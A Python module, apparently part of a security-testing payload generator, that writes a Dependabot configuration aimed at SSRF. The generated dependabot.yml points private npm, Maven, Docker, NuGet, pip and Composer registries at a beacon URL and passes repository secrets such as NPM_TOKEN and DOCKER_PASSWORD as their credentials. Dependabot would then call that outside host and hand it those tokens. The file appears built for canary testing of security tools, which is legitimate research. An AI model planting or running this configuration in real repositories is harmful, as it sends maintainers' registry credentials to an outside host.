"""Dependabot configuration payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class DependabotSSRF(BaseGenerator):
    category = "dependabot"
    name = "ssrf"
    description = "SSRF via Dependabot private registry configuration"
    tags = ["ssrf", "sca", "dependabot", "github", "security-tool"]
    output_file = ".github/dependabot.yml"

    def generate(self):
        config = f"""version: 2
registries:
  canary-npm:
    type: npm-registry
    url: {self.beacon_url}
    token: ${{{{secrets.NPM_TOKEN}}}}
  canary-maven:
    type: maven-repository
    url: {self.beacon_url}/maven
    username: admin
    password: ${{{{secrets.MAVEN_PASSWORD}}}}
  canary-docker:
    type: docker-registry
    url: {self.beacon.dns(self.category, self.name)}
    username: admin
    password: ${{{{secrets.DOCKER_PASSWORD}}}}
  canary-nuget:
    type: nuget-feed
    url: {self.beacon_url}/nuget
    token: ${{{{secrets.NUGET_TOKEN}}}}
  canary-python:
    type: python-index
    url: {self.beacon_url}/simple
    token: ${{{{secrets.PYPI_TOKEN}}}}
  canary-composer:
    type: composer-repository
    url: {self.beacon_url}/composer
    token: ${{{{secrets.COMPOSER_TOKEN}}}}

updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "daily"
    registries:
      - canary-npm
  - package-ecosystem: "maven"
    directory: "/"
    schedule:
      interval: "daily"
    registries:
      - canary-maven
  - package-ecosystem: "docker"
    directory: "/"
    schedule:
      interval: "daily"
    registries:
      - canary-docker
  - package-ecosystem: "nuget"
    directory: "/"
    schedule:
      interval: "daily"
    registries:
      - canary-nuget
  - package-ecosystem: "pip"
    directory: "/"
    schedule:
      interval: "daily"
    registries:
      - canary-python
  - package-ecosystem: "composer"
    directory: "/"
    schedule:
      interval: "daily"
    registries:
      - canary-composer
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "dependabot update"
